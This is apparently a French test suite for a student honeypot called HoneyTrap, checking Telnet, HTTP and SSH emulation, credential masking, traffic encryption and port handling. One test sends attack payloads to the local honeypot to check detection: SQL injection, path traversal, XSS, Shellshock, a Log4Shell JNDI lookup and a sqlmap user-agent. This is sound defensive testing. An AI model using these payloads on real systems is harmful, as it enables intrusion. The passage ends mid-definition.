# -*- coding: utf-8 -*-
"""
Tests automatiques de HoneyTrap — Imen Alouani · Molka Ben Sdira · Yasmine Labassi

Chaque test démarre un VRAI honeypot sur des ports libres de 127.0.0.1 et s'y
connecte avec de vrais clients (sockets TCP, client SSH paramiko, client ssh.exe
de Windows, simulateur d'attaquants). Aucun résultat n'est simulé.

Lancement (depuis le dossier du projet) :
    python -m unittest -v tests.test_honeypot
"""
import io
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path

sys.dont_write_bytecode = True
RACINE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(RACINE))

import honeypot as hp  # noqa: E402

try:
    import paramiko
except ImportError:  # les tests SSH chiffrés seront ignorés
    paramiko = None

from rich.console import Console  # noqa: E402
from rich.live import Live  # noqa: E402

_IAC = re.compile(rb"\xff[\xfb-\xfe].|\xff[\xf0-\xfa]", re.DOTALL)


def trouver_client_openssh():
    """Client OpenSSH du système (Windows, Linux ou macOS), ou None s'il est absent."""
    candidats = [r"C:\Windows\System32\OpenSSH\ssh.exe"] if os.name == "nt" else []
    candidats.append(shutil.which("ssh"))
    return next((c for c in candidats if c and os.path.exists(c)), None)


CLIENT_SSH = trouver_client_openssh()


def script_mot_de_passe(dossier: Path, mot_de_passe: str) -> Path:
    """Programme SSH_ASKPASS qui fournit le mot de passe au client ssh (selon le système)."""
    if os.name == "nt":
        script = dossier / "askpass.cmd"
        script.write_text(f"@echo {mot_de_passe}\r\n", encoding="ascii")
    else:
        script = dossier / "askpass.sh"
        script.write_text(f"#!/bin/sh\necho '{mot_de_passe}'\n", encoding="ascii")
        script.chmod(0o700)
    return script


def options_ssh(dossier: Path, port: int):
    return ["-o", "StrictHostKeyChecking=no", "-o", f"UserKnownHostsFile={dossier / 'known_hosts'}",
            "-o", "ConnectTimeout=10", "-p", str(port)]


class Relais:
    """Proxy TCP transparent placé entre un client et le honeypot.

    Il enregistre TOUS les octets qui passent « sur le câble », comme le ferait un
    analyseur réseau : on peut ainsi vérifier de façon indépendante du serveur que le
    trafic est bien chiffré.
    """

    def __init__(self, port_cible: int):
        self.port_cible = port_cible
        self.vers_serveur = bytearray()
        self.vers_client = bytearray()
        self._ecoute = socket.socket()
        self._ecoute.bind(("127.0.0.1", 0))
        self._ecoute.listen(5)
        self.port = self._ecoute.getsockname()[1]
        threading.Thread(target=self._accepter, daemon=True).start()

    def _accepter(self):
        while True:
            try:
                client, _ = self._ecoute.accept()
            except OSError:
                return
            serveur = socket.create_connection(("127.0.0.1", self.port_cible))
            threading.Thread(target=self._pomper, args=(client, serveur, self.vers_serveur), daemon=True).start()
            threading.Thread(target=self._pomper, args=(serveur, client, self.vers_client), daemon=True).start()

    @staticmethod
    def _pomper(source, destination, enregistrement):
        try:
            while True:
                donnees = source.recv(65536)
                if not donnees:
                    break
                enregistrement.extend(donnees)
                destination.sendall(donnees)
        except OSError:
            pass
        finally:
            for s in (source, destination):
                try:
                    s.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
                s.close()

    def trafic(self) -> bytes:
        return bytes(self.vers_serveur) + bytes(self.vers_client)

    def fermer(self):
        self._ecoute.close()


CHIFFREMENTS_SSH = {"aes128-ctr", "aes192-ctr", "aes256-ctr", "aes128-gcm@openssh.com",
                    "aes256-gcm@openssh.com", "chacha20-poly1305@openssh.com"}


def port_libre() -> int:
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


class Honeypot:
    """Démarre un honeypot réel dans un dossier temporaire (gestionnaire de contexte)."""

    def __init__(self, services=("telnet", "http"), masquer=True, seuil=3, repli=True, ecoutes=None):
        self.dossier = Path(tempfile.mkdtemp(prefix="honeytrap_test_"))
        ecoutes = ecoutes or [(port_libre(), s) for s in services]
        self.config = hp.Configuration(ecoutes=ecoutes, dossier_sortie=self.dossier,
                                       seuil_acceptation=seuil, repli_ports=repli,
                                       afficher_mots_de_passe=not masquer)
        self.journal = hp.Journal(self.dossier)
        self.moniteur = hp.Moniteur(self.journal, hp.DetecteurMenaces(), hp.AnalyseurComportemental(),
                                    masquer_mots_de_passe=masquer)
        self.serveur = hp.ServeurHoneypot(self.config, self.moniteur)

    def __enter__(self):
        self.demarre = self.serveur.demarrer()
        return self

    def __exit__(self, *exc):
        self.serveur.arreter()
        shutil.rmtree(self.dossier, ignore_errors=True)

    def port(self, service):
        return next(p for p, s in self.serveur.ports_actifs if s == service)

    def sessions(self, service=None):
        return [s for s in self.moniteur.sessions_dict() if service in (None, s["service"])]

    def alertes(self, ip=None):
        return {a["regle"] for s in self.sessions() if ip in (None, s["ip_source"]) for a in s["alertes"]}

    def textes_journaux(self):
        return (self.journal.fichier_texte.read_text("utf-8") + "\n"
                + self.journal.fichier_json.read_text("utf-8"))

    @staticmethod
    def attendre(condition, delai=8.0):
        limite = time.time() + delai
        while time.time() < limite:
            if condition():
                return True
            time.sleep(0.05)
        return condition()


class ClientTCP:
    """Client TCP brut (comme netcat), avec filtrage des séquences Telnet."""

    def __init__(self, port, ip_source=None):
        self.sock = socket.socket()
        if ip_source:
            self.sock.bind((ip_source, 0))
        self.sock.connect(("127.0.0.1", port))
        self.sock.settimeout(0.2)
        self.brut = b""

    def lire(self, fins=None, delai=6.0) -> str:
        """Lit jusqu'à ce que la réponse se termine par l'un des textes `fins`."""
        fins = (fins,) if isinstance(fins, str) else fins
        donnees = b""
        limite = time.time() + delai
        while time.time() < limite:
            try:
                bloc = self.sock.recv(4096)
                if not bloc:
                    break
                donnees += bloc
            except socket.timeout:
                pass
            texte = _IAC.sub(b"", donnees).decode("utf-8", "replace")
            if fins and texte.endswith(fins):
                break
        self.brut += donnees
        return _IAC.sub(b"", donnees).decode("utf-8", "replace")

    def envoyer(self, ligne: str):
        self.sock.sendall((ligne + "\r\n").encode("utf-8"))

    def commande(self, ligne: str) -> str:
        self.envoyer(ligne)
        return self.lire(("# ", "$ ", "logout\r\n"))

    def fermer(self):
        self.sock.close()


def login_telnet(client, utilisateur="root", mot_de_passe="toor") -> str:
    client.lire("login: ")
    client.envoyer(utilisateur)
    client.lire("Password: ")
    client.envoyer(mot_de_passe)
    return client.lire(("# ", "$ ", "login: "), delai=8)


def requete_http(port, brut: bytes, ip_source=None):
    """Envoie une requête HTTP brute ; renvoie (ligne de statut, en-têtes, corps)."""
    s = socket.socket()
    if ip_source:
        s.bind((ip_source, 0))
    s.connect(("127.0.0.1", port))
    s.settimeout(5)
    s.sendall(brut)
    reponse = b""
    try:
        while True:
            bloc = s.recv(65536)
            if not bloc:
                break
            reponse += bloc
    except socket.timeout:
        pass
    s.close()
    entete, _, corps = reponse.partition(b"\r\n\r\n")
    lignes = entete.decode("latin-1").split("\r\n")
    en_tetes = {l.split(":", 1)[0].lower(): l.split(":", 1)[1].strip() for l in lignes[1:] if ":" in l}
    return lignes[0], en_tetes, corps


def get(port, chemin, user_agent="test-client", ip_source=None):
    return requete_http(port, f"GET {chemin} HTTP/1.1\r\nHost: x\r\nUser-Agent: {user_agent}\r\n\r\n"
                        .encode(), ip_source)


def post(port, chemin, corps: str, ip_source=None):
    return requete_http(port, (f"POST {chemin} HTTP/1.1\r\nHost: x\r\nContent-Type: application/"
                               f"x-www-form-urlencoded\r\nContent-Length: {len(corps.encode())}\r\n\r\n"
                               f"{corps}").encode(), ip_source)


# =============================================================================
#  TELNET
# =============================================================================
class TestTelnet(unittest.TestCase):

    def test_negociation_et_banniere(self):
        with Honeypot(("telnet",)) as h:
            c = ClientTCP(h.port("telnet"))
            texte = c.lire("login: ")
            c.fermer()
            self.assertIn(bytes([255, 251, 1]), c.brut, "IAC WILL ECHO attendu")
            self.assertIn(bytes([255, 251, 3]), c.brut, "IAC WILL SGA attendu")
            self.assertIn("Ubuntu 20.04.6 LTS", texte)
            self.assertTrue(texte.endswith("srv-prod-01 login: "))

    def test_login_echec_puis_succes_et_commandes_journalisees(self):
        with Honeypot(("telnet",)) as h:
            c = ClientTCP(h.port("telnet"), "127.0.0.21")
            c.lire("login: ")
            c.envoyer("root")
            c.lire("Password: ")
            c.envoyer("MauvaisMotDePasse9")
            self.assertIn("Login incorrect", c.lire("login: ", delai=8))
            c.envoyer("root")
            c.lire("Password: ")
            c.envoyer("toor")
            accueil = c.lire("# ", delai=8)
            self.assertIn("Welcome to Ubuntu", accueil)
            self.assertTrue(accueil.endswith("root@srv-prod-01:~# "))
            self.assertIn("root", c.commande("whoami"))
            self.assertIn("Linux srv-prod-01", c.commande("uname -a"))
            self.assertIn("srv-prod-01", c.commande("cat /etc/hostname"))
            self.assertIn("logout", c.commande("exit"))
            c.fermer()
            self.assertTrue(h.attendre(lambda: h.sessions("telnet") and h.sessions("telnet")[0]["fin"]))
            s = h.sessions("telnet")[0]
            self.assertEqual(s["ip_source"], "127.0.0.21")
            self.assertEqual([c["commande"] for c in s["commandes"]],
                             ["whoami", "uname -a", "cat /etc/hostname", "exit"])
            self.assertEqual([i["succes"] for i in s["identifiants"]], [False, True])
            journaux = h.textes_journaux()
            self.assertIn("$ whoami", journaux)
            self.assertIn('"commande": "uname -a"', journaux)

    def test_echo_serveur_retour_arriere_et_mot_de_passe_non_affiche(self):
        with Honeypot(("telnet",)) as h:
            c = ClientTCP(h.port("telnet"))
            c.lire("login: ")
            c.sock.sendall(bytes([255, 253, 1, 255, 253, 3]))  # DO ECHO, DO SGA
            for octet in b"roox\x7ft\r\n":
                c.sock.sendall(bytes([octet]))
                time.sleep(0.02)
            echo = c.lire("Password: ")
            self.assertIn("roo", echo)
            self.assertIn(b"\x08 \x08", c.brut, "effacement visuel du retour arrière")
            for octet in b"toor\r\n":
                c.sock.sendall(bytes([octet]))
                time.sleep(0.02)
            apres = c.lire("# ", delai=8)
            self.assertNotIn("toor", apres)
            c.fermer()
            self.assertTrue(h.attendre(lambda: h.sessions("telnet")[0]["identifiants"]))
            self.assertEqual(h.sessions("telnet")[0]["identifiants"][0]["utilisateur"], "root")

    def test_cinq_sessions_telnet_simultanees(self):
        with Honeypot(("telnet",)) as h:
            resultats = {}

            def attaquant(n):
                c = ClientTCP(h.port("telnet"), f"127.0.0.{30 + n}")
                login_telnet(c, "root", "123456")
                resultats[n] = c.commande(f"echo attaquant{n}")
                c.commande("exit")
                c.fermer()

            fils = [threading.Thread(target=attaquant, args=(n,)) for n in range(5)]
            for f in fils:
                f.start()
            for f in fils:
                f.join(30)
            self.assertEqual(len(resultats), 5)
            for n in range(5):
                self.assertIn(f"attaquant{n}", resultats[n])
            self.assertTrue(h.attendre(lambda: len([s for s in h.sessions("telnet") if s["fin"]]) == 5))
            self.assertEqual(len({s["ip_source"] for s in h.sessions("telnet")}), 5)


# =============================================================================
#  HTTP
# =============================================================================
class TestHTTP(unittest.TestCase):

    def test_page_de_connexion(self):
        with Honeypot(("http",)) as h:
            statut, en_tetes, corps = get(h.port("http"), "/")
            self.assertEqual(statut, "HTTP/1.1 200 OK")
            self.assertEqual(en_tetes["server"], "Apache/2.4.41 (Ubuntu)")
            self.assertIn("PHPSESSID=", en_tetes["set-cookie"])
            self.assertIn("Console d'administration", corps.decode())
            self.assertEqual(int(en_tetes["content-length"]), len(corps))

    def test_404_apache(self):
        with Honeypot(("http",)) as h:
            statut, _, corps = get(h.port("http"), "/inexistant")
            self.assertEqual(statut, "HTTP/1.1 404 Not Found")
            self.assertIn(f"Port {h.port('http')}", corps.decode())

    def test_head_sans_corps(self):
        with Honeypot(("http",)) as h:
            statut, en_tetes, corps = requete_http(h.port("http"), b"HEAD / HTTP/1.1\r\nHost: x\r\n\r\n")
            self.assertEqual(statut, "HTTP/1.1 200 OK")
            self.assertGreater(int(en_tetes["content-length"]), 0)
            self.assertEqual(corps, b"")

    def test_requete_invalide_400(self):
        with Honeypot(("http",)) as h:
            statut, _, _ = requete_http(h.port("http"), b"BONJOUR\r\n\r\n")
            self.assertEqual(statut, "HTTP/1.1 400 Bad Request")

    def test_fichiers_appats(self):
        with Honeypot(("http",)) as h:
            statut, en_tetes, corps = get(h.port("http"), "/robots.txt")
            self.assertEqual((statut, en_tetes["content-type"]), ("HTTP/1.1 200 OK", "text/plain"))
            self.assertIn("Disallow: /admin/", corps.decode())
            _, _, corps = get(h.port("http"), "/.env", ip_source="127.0.0.40")
            self.assertIn("DB_PASSWORD=", corps.decode())
            self.assertTrue(h.attendre(lambda: "fichiers_sensibles" in h.alertes("127.0.0.40")))

    def test_formulaire_capture_et_masque(self):
        with Honeypot(("http",)) as h:
            statut, _, corps = post(h.port("http"), "/login", "username=admin&password=Zebra%23Unique77")
            self.assertEqual(statut, "HTTP/1.1 200 OK")
            self.assertIn("Identifiant ou mot de passe incorrect", corps.decode())
            self.assertTrue(h.attendre(lambda: h.sessions("http") and h.sessions("http")[0]["identifiants"]))
            ident = h.sessions("http")[0]["identifiants"][0]
            self.assertEqual(ident["utilisateur"], "admin")
            self.assertTrue(ident["masque"])
            self.assertRegex(ident["mot_de_passe"], r"^\*{12} #[0-9a-f]{8}$")
            journaux = h.textes_journaux()
            self.assertNotIn("Zebra", journaux)
            self.assertIn("password=************+#", journaux)

    def test_injection_sql_dans_mot_de_passe_detectee_malgre_masquage(self):
        with Honeypot(("http",)) as h:
            post(h.port("http"), "/login", "username=a&password=%27+OR+%271%27%3D%271", "127.0.0.41")
            self.assertTrue(h.attendre(lambda: "injection_sql" in h.alertes("127.0.0.41")))
            self.assertNotIn("OR '1'='1", h.textes_journaux())

    def test_detection_attaques_web(self):
        with Honeypot(("http",)) as h:
            p = h.port("http")
            cas = {
                "injection_sql": ("/index.php?id=1%27%20OR%20%271%27%3D%271", "Mozilla/5.0"),
                "traversee_repertoires": ("/..%2f..%2f..%2fetc%2fpasswd", "Mozilla/5.0"),
                "xss": ("/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "Mozilla/5.0"),
                "shellshock": ("/cgi-bin/status", "() { :; }; /bin/cat /etc/hostname"),
                "log4shell": ("/api", "${jndi:ldap://203.0.113.9/a}"),
                "scanner_web": ("/", "sqlmap/1.7.2#stable"),
            }
            for n, (regle, (chemin, ua)) in enumerate(cas.items()):
                ip = f"127.0.0.{50 + n}"
                get(p, chemin, ua, ip)
                self.assertTrue(h.attendre(lambda: regle in h.alertes(ip)), f"{regle} non détectée")

    def test_connexion_vide_ignoree(self):
        with Honeypot(("http",)) as h:
            s = socket.create_connection(("127.0.0.1", h.port("http")))
            s.close()
            time.sleep(1.5)
            self.assertEqual(h.sessions("http"), [])

    def test_corps_recu_en_plusieurs_morceaux(self):
        with Honeypot(("http",)) as h:
            corps = "username=morceaux&password=abc"
            s = socket.create_connection(("127.0.0.1", h.port("http")))
            s.sendall(f"POST /login HTTP/1.1\r\nHost: x\r\nContent-Length: {len(corps)}\r\n\r\n".encode())
            time.sleep(0.3)
            s.sendall(corps[:10].encode())
            time.sleep(0.3)
            s.sendall(corps[10:].encode())
            s.settimeout(5)
            self.assertTrue(s.recv(100).startswith(b"HTTP/1.1 200"))
            s.close()
            self.assertTrue(h.attendre(lambda: h.sessions("http") and h.sessions("http")[0]["identifiants"]))
            self.assertEqual(h.sessions("http")[0]["identifiants"][0]["utilisateur"], "morceaux")


# =============================================================================
#  SSH (protocole chiffré réel + mode texte)
# =============================================================================
@unittest.skipIf(paramiko is None, "paramiko non installé")
class TestSSH(unittest.TestCase):

    @classmethod
    def setUpClass(cls):
        cls.h = Honeypot(("ssh",)).__enter__()
        cls.port = cls.h.port("ssh")

    @classmethod
    def tearDownClass(cls):
        cls.h.__exit__(None, None, None)

    def _client(self, mot_de_passe="123456", utilisateur="root"):
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect("127.0.0.1", self.port, username=utilisateur, password=mot_de_passe,
                       look_for_keys=False, allow_agent=False, timeout=15, banner_timeout=15)
        return client

    @staticmethod
    def _lire_canal(canal, fin, delai=8):
        texte, limite = "", time.time() + delai
        while time.time() < limite and not texte.endswith(fin):
            if canal.recv_ready():
                texte += canal.recv(4096).decode("utf-8", "replace")
            else:
                time.sleep(0.05)
        return texte

    def test_shell_interactif_chiffre(self):
        client = self._client()
        transport = client.get_transport()
        self.assertTrue(transport.is_active())
        self.assertEqual(transport.remote_version, hp.ServiceSSH.BANNIERE)
        self.assertIsNotNone(transport.remote_cipher)
        canal = client.invoke_shell(term="xterm")
        self.assertIn("Welcome to Ubuntu", self._lire_canal(canal, "# "))
        canal.send("whoami\r")
        self.assertIn("root", self._lire_canal(canal, "# "))
        canal.send("cat /root/notes.txt\r")
        self.assertIn("identifiants BDD", self._lire_canal(canal, "# "))
        canal.send("exit\r")
        self._lire_canal(canal, "logout\r\n", 3)
        client.close()
        self.assertTrue(self.h.attendre(lambda: any("cat /root/notes.txt" in [c["commande"] for c in s["commandes"]]
                                                    for s in self.h.sessions("ssh"))))
        session = next(s for s in self.h.sessions("ssh")
                       if any(c["commande"] == "cat /root/notes.txt" for c in s["commandes"]))
        self.assertTrue(session["client"].startswith("SSH-2.0-paramiko"))
        self.assertTrue(session["authentifie"])
        self.assertIn("honeytoken", {a["regle"] for a in session["alertes"]})

    def test_commande_exec(self):
        client = self._client()
        _, sortie, _ = client.exec_command("uname -a", timeout=10)
        texte = sortie.read().decode()
        statut = sortie.channel.recv_exit_status()
        client.close()
        self.assertIn("Linux srv-prod-01", texte)
        self.assertEqual(statut, 0)

    def test_mauvais_mots_de_passe_puis_acces(self):
        sock = socket.create_connection(("127.0.0.1", self.port))
        transport = paramiko.Transport(sock)
        transport.start_client(timeout=15)
        for mauvais in ("pas-bon-1", "pas-bon-2"):
            with self.assertRaises(paramiko.AuthenticationException):
                transport.auth_password("deploy", mauvais)
        transport.auth_password("deploy", "pas-bon-3")  # 3e tentative acceptée (politique)
        self.assertTrue(transport.is_authenticated())
        transport.close()
        self.assertTrue(self.h.attendre(lambda: any(
            [i["utilisateur"] for i in s["identifiants"]] == ["deploy"] * 3 for s in self.h.sessions("ssh"))))
        s = next(s for s in self.h.sessions("ssh") if [i["utilisateur"] for i in s["identifiants"]] == ["deploy"] * 3)
        self.assertEqual([i["succes"] for i in s["identifiants"]], [False, False, True])
        self.assertNotIn("pas-bon", json.dumps(s))

    def test_tunnel_refuse(self):
        client = self._client()
        with self.assertRaises(paramiko.ChannelException):
            client.get_transport().open_channel("direct-tcpip", ("10.0.0.1", 80), ("127.0.0.1", 5555))
        client.close()
        self.assertTrue(self.h.attendre(lambda: "Tentative de tunnel SSH refusée" in self.h.textes_journaux()))

    # --- Vérifications INDÉPENDANTES du chiffrement (ne font pas confiance au serveur) ----

    def test_trafic_reseau_chiffre_verifie_par_ecoute(self):
        """Un relais enregistre les octets réellement échangés : ni le mot de passe ni les
        commandes ni leurs réponses ne doivent y apparaître en clair."""
        relais = Relais(self.port)
        self.addCleanup(relais.fermer)
        secret, marqueur = "MotDePasse-Tres-Secret-91", "MARQUEUR_EN_CLAIR_4242"
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        # 1re tentative refusée puis acceptée : le mot de passe circule donc deux fois.
        with self.assertRaises(paramiko.AuthenticationException):
            client.connect("127.0.0.1", relais.port, username="audit", password=secret,
                           look_for_keys=False, allow_agent=False, timeout=15)
        client.connect("127.0.0.1", relais.port, username="audit", password="123456",
                       look_for_keys=False, allow_agent=False, timeout=15)
        canal = client.invoke_shell()
        self._lire_canal(canal, "$ ")
        canal.send(f"echo {marqueur}\r")
        sortie = self._lire_canal(canal, "$ ")
        client.close()
        time.sleep(0.5)
        trafic = relais.trafic()
        self.assertIn(marqueur, sortie, "la commande a bien été exécutée (côté client, déchiffré)")
        self.assertTrue(trafic.startswith(b"SSH-2.0-"), "seule la bannière de version circule en clair")
        self.assertIn(b"SSH-2.0-OpenSSH_8.2p1", bytes(relais.vers_client))
        self.assertGreater(len(trafic), 2000)
        for en_clair in (secret, marqueur, "echo", "Welcome to Ubuntu", "123456"):
            self.assertNotIn(en_clair.encode(), trafic, f"« {en_clair} » visible sur le réseau")

    def test_cle_et_chiffrement_verifies_cote_client(self):
        """Le client compare lui-même la clé du serveur au fichier de clé et lit l'algorithme négocié."""
        client = self._client()
        transport = client.get_transport()
        cle_vue = transport.get_remote_server_key()
        cle_fichier = paramiko.RSAKey(filename=str(self.h.dossier / "ssh_host_rsa_key"))
        self.assertEqual(cle_vue.get_fingerprint(), cle_fichier.get_fingerprint())
        self.assertIn(transport.remote_cipher, CHIFFREMENTS_SSH)
        self.assertIn(transport.local_cipher, CHIFFREMENTS_SSH)
        client.close()

    @unittest.skipIf(CLIENT_SSH is None, "aucun client OpenSSH sur ce système")
    def test_client_openssh_negociation_chiffree(self):
        """Le client OpenSSH officiel (Windows, Linux ou macOS) négocie le chiffrement.
        Sa propre sortie de diagnostic (-vv) sert de preuve indépendante."""
        res = subprocess.run([CLIENT_SSH, "-vv", "-o", "BatchMode=yes", *options_ssh(self.h.dossier, self.port),
                              "root@127.0.0.1", "whoami"], capture_output=True, text=True, timeout=30,
                             stdin=subprocess.DEVNULL)
        chiffres = re.findall(r"kex: server->client cipher: (\S+)", res.stderr)
        self.assertTrue(chiffres, res.stderr[-400:])
        self.assertIn(chiffres[0], CHIFFREMENTS_SSH)
        self.assertIn("Remote protocol version 2.0, remote software version OpenSSH_8.2p1", res.stderr)
        self.assertIn("Permission denied", res.stderr)  # BatchMode : aucun mot de passe fourni

    @unittest.skipIf(CLIENT_SSH is None, "aucun client OpenSSH sur ce système")
    def test_client_openssh_connexion_complete_a_travers_le_relais(self):
        """Connexion complète avec le client OpenSSH (mot de passe via SSH_ASKPASS),
        à travers le relais : la commande et sa réponse ne circulent pas en clair."""
        relais = Relais(self.port)
        self.addCleanup(relais.fermer)
        script = script_mot_de_passe(self.h.dossier, "123456")
        env = dict(os.environ, SSH_ASKPASS=str(script), SSH_ASKPASS_REQUIRE="force",
                   DISPLAY=os.environ.get("DISPLAY", "localhost:0"))
        res = subprocess.run([CLIENT_SSH, "-vv", *options_ssh(self.h.dossier, relais.port),
                              "-o", "PubkeyAuthentication=no", "-o", "PreferredAuthentications=password",
                              "-o", "NumberOfPasswordPrompts=1", "root@127.0.0.1", "echo MARQUEUR_OPENSSH_77"],
                             capture_output=True, text=True, timeout=40, env=env, stdin=subprocess.DEVNULL)
        if "MARQUEUR_OPENSSH_77" not in res.stdout:
            self.skipTest(f"SSH_ASKPASS non pris en charge par ce client (code {res.returncode}) : "
                          f"{res.stderr.strip().splitlines()[-1] if res.stderr.strip() else ''}")
        self.assertEqual(res.returncode, 0)
        self.assertRegex(res.stderr, r"Authenticated to .* using \"password\"")
        time.sleep(0.5)
        self.assertNotIn(b"MARQUEUR_OPENSSH_77", relais.trafic())
        self.assertNotIn(b"123456", relais.trafic())

    def test_cle_hote_persistante(self):
        fichier = self.h.dossier / "ssh_host_rsa_key"
        self.assertTrue(fichier.is_file())
        empreinte_1 = hp.charger_cle_hote(self.h.dossier).get_fingerprint()
        empreinte_2 = hp.ServiceSSH(self.h.config, self.h.moniteur).cle_hote.get_fingerprint()
        self.assertEqual(empreinte_1, empreinte_2)


class TestSSHModeTexte(unittest.TestCase):
    """Mode texte : fonctionne avec ou sans paramiko."""

    def test_mode_texte_pour_client_tcp_brut(self):
        with Honeypot(("ssh",)) as h:
            c = ClientTCP(h.port("ssh"), "127.0.0.61")
            debut = c.lire("login as: ", delai=8)
            self.assertTrue(debut.startswith(hp.ServiceSSH.BANNIERE))
            c.envoyer("root")
            c.lire("password: ")
            c.envoyer("123456")
            c.lire("# ", delai=8)
            self.assertIn("root", c.commande("whoami"))
            c.commande("exit")
            c.fermer()

    def test_fonctionnement_sans_paramiko(self):
        """Lance le VRAI programme en rendant paramiko introuvable : le service SSH doit
        basculer en mode texte, sans clé d'hôte, et identifier un vrai client SSH."""
        dossier = Path(tempfile.mkdtemp(prefix="honeytrap_sans_paramiko_"))
        self.addCleanup(shutil.rmtree, dossier, True)
        port = port_libre()
        code = ("import sys, runpy; sys.modules['paramiko'] = None; "
                f"sys.argv = ['honeypot.py'] + sys.argv[1:]; runpy.run_path({str(RACINE / 'honeypot.py')!r}, "
                "run_name='__main__')")
        proc = subprocess.Popen([sys.executable, "-c", code, "-p", str(port), "-s", "ssh", "--no-live",
                                 "--duration", "6", "-o", str(dossier)], stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, text=True, encoding="utf-8")
        self.assertTrue(Honeypot.attendre(lambda: (dossier / "ports_actifs.json").exists(), 15))
        c = ClientTCP(port)
        c.sock.sendall(b"SSH-2.0-OpenSSH_9.6\r\n")
        banniere = c.lire(None, delai=3)
        c.fermer()
        sortie, _ = proc.communicate(timeout=60)
        self.assertEqual(proc.returncode, 0, sortie[-500:])
        self.assertTrue(banniere.startswith(hp.ServiceSSH.BANNIERE))
        self.assertIn("mode texte (installer paramiko)", sortie)
        self.assertFalse((dossier / "ssh_host_rsa_key").exists())
        self.assertIn("Client SSH réel détecté : SSH-2.0-OpenSSH_9.6",
                      (dossier / "honeypot.log").read_text("utf-8"))


# =============================================================================
#  CONFLITS DE PORTS
# =============================================================================
OCCUPANT = ("import socket,sys,time\n"
            "s=socket.socket(); s.bind((sys.argv[1], int(sys.argv[2]))); s.listen(5)\n"
            "print('pret', flush=True); time.sleep(60)")


class TestPorts(unittest.TestCase):

    def _occuper(self, adresse, port):
        """Un AUTRE programme (processus séparé) occupe le port."""
        proc = subprocess.Popen([sys.executable, "-c", OCCUPANT, adresse, str(port)],
                                stdout=subprocess.PIPE, text=True)
        self.assertEqual(proc.stdout.readline().strip(), "pret")

        def arreter():
            proc.kill()
            proc.wait()
            proc.stdout.close()

        self.addCleanup(arreter)
        return proc

    def test_repli_si_port_occupe_par_un_autre_programme(self):
        port = port_libre()
        self._occuper("127.0.0.1", port)
        with Honeypot(ecoutes=[(port, "http")]) as h:
            self.assertTrue(h.demarre)
            nouveau = h.port("http")
            self.assertNotEqual(nouveau, port)
            self.assertTrue(port < nouveau <= port + 20)
            self.assertIn(f"Port {port} occupé", h.serveur.avertissements[0])
            self.assertEqual(json.loads((h.dossier / "ports_actifs.json").read_text())["ports"]["http"], nouveau)
            self.assertEqual(get(nouveau, "/")[0], "HTTP/1.1 200 OK")

    def test_repli_si_port_occupe_sur_toutes_les_interfaces(self):
        port = port_libre()
        self._occuper("0.0.0.0", port)
        with Honeypot(ecoutes=[(port, "http")]) as h:
            self.assertNotEqual(h.port("http"), port)
            self.assertEqual(get(h.port("http"), "/")[0], "HTTP/1.1 200 OK")

    def test_mode_strict(self):
        port = port_libre()
        self._occuper("127.0.0.1", port)
        with Honeypot(ecoutes=[(port, "http")], repli=False) as h:
            self.assertFalse(h.demarre)
            self.assertIn("--strict-ports", h.serveur.erreurs[0])

    def test_autres_services_non_affectes(self):
        occupe, libre = port_libre(), port_libre()
        self._occuper("127.0.0.1", occupe)
        with Honeypot(ecoutes=[(libre, "telnet"), (occupe, "http")]) as h:
            self.assertEqual(h.port("telnet"), libre)
            self.assertNotEqual(h.port("http"), occupe)

    def test_redemarrage_immediat_sur_le_meme_port(self):
        port = port_libre()
        with Honeypot(ecoutes=[(port, "http")]) as h:
            for _ in range(3):
                get(port, "/")
        with Honeypot(ecoutes=[(port, "http")]) as h2:
            self.assertEqual(h2.port("http"), port, "le port libéré doit être réutilisé tel quel")

    def test_arret_libere_le_port_immediatement(self):
        """Même avec des attaquants encore connectés (dont un client SSH bloqué en pleine
        négociation), l'arrêt ferme tout et le redémarrage reprend les mêmes ports."""
        ecoutes = [(port_libre(), "ssh"), (port_libre(), "telnet"), (port_libre(), "http")]
        h = Honeypot(ecoutes=ecoutes).__enter__()
        clients = []
        for port, service in ecoutes:
            c = socket.create_connection(("127.0.0.1", port))
            if service == "ssh":
                c.sendall(b"SSH-2.0-OpenSSH_9.0\r\n")          # puis plus rien
            elif service == "http":
                c.sendall(b"GET / HTTP/1.1\r\n")               # requête jamais terminée
            clients.append(c)
        time.sleep(2)
        debut = time.monotonic()
        h.serveur.arreter()
        duree = time.monotonic() - debut
        vivants = sum(t.is_alive() for t in h.serveur._threads_clients)
        shutil.rmtree(h.dossier, ignore_errors=True)
        self.addCleanup(lambda: [c.close() for c in clients])
        self.assertLess(duree, 1.5, f"arrêt trop lent : {duree:.1f} s")
        self.assertEqual(vivants, 0)
        with Honeypot(ecoutes=ecoutes) as h2:
            self.assertEqual(h2.serveur.ports_actifs, ecoutes)
            self.assertEqual(h2.serveur.avertissements, [])

    def test_redemarrage_entre_deux_processus(self):
        ports = [port_libre() for _ in range(3)]

        def lancer(dossier):
            return [sys.executable, str(RACINE / "honeypot.py"), "-p", *map(str, ports), "-s", "ssh",
                    "telnet", "http", "--no-live", "--duration", "4", "-o", str(dossier)]

        d1, d2 = (Path(tempfile.mkdtemp(prefix="honeytrap_proc_")) for _ in range(2))
        self.addCleanup(shutil.rmtree, d1, True)
        self.addCleanup(shutil.rmtree, d2, True)
        premier = subprocess.Popen(lancer(d1), stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self.assertTrue(Honeypot.attendre(lambda: (d1 / "ports_actifs.json").exists(), 15))
        restants = [socket.create_connection(("127.0.0.1", p)) for p in ports]
        self.addCleanup(lambda: [c.close() for c in restants])
        for p in ports:  # trafic qui laisse des connexions fermées côté serveur (TIME_WAIT)
            if p == ports[2]:
                get(p, "/")
        premier.wait(30)
        second = subprocess.run(lancer(d2), capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(second.returncode, 0)
        self.assertNotIn("occupé", second.stdout)
        self.assertEqual(json.loads((d2 / "ports_actifs.json").read_text())["ports"],
                         {"ssh": ports[0], "telnet": ports[1], "http": ports[2]})

    def test_simulateur_suit_le_port_de_repli(self):
